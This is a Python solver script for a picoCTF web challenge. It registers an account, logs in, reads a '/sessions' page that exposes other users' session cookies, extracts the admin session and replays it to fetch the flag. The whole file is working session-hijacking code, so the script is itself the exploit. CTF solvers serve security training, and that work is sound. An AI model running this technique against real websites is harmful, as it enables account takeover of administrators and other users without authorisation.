import requests
import re
from sys import argv

try:
    url = argv[1]
except IndexError:
    print("Usage: python solver.py <challenge-URL>")
    exit(1)

username = "un"
password = "pw"

def register(username, password):
    data = {
        "username": username,
        "password": password,
        "conf_password": password
    }
    response = requests.post(url + "/register", data=data)
    if response.status_code == 200:
        return "Registration successful"
    return "Registration failed"

def login(username, password):
    data = {
        "username": username,
        "password": password
    }
    response = requests.post(url + "/login", data=data)
    if response.status_code == 200:
        return response.cookies.get("session")
    return "Login failed"


def steal_session():
    session_cookie = login("un", "pw")
    response = requests.get(url + "/sessions", cookies={"session": session_cookie})
    admin_session = ""
    if "admin" in response.text:
        admin_session = response.text.split("session:")[1].split(",")[0]

    if admin_session:
        return admin_session
    return "Failed to steal admin session"

def get_flag(admin_session):
    response = requests.get(url, cookies={"session": admin_session})
    raw_flag = re.findall(r"picoCTF\{.*?\}", response.text)
    # flag = str(raw_flag).split("['")[1].split("']")[0]
    return raw_flag


def main():
    print(register(username, password))
    print(f"user session: {login(username, password)}")
    print(f"Admin Session: {steal_session()}")
    print(f"\nFlag: {get_flag(steal_session())}\n")


if __name__ == "__main__":
    main()
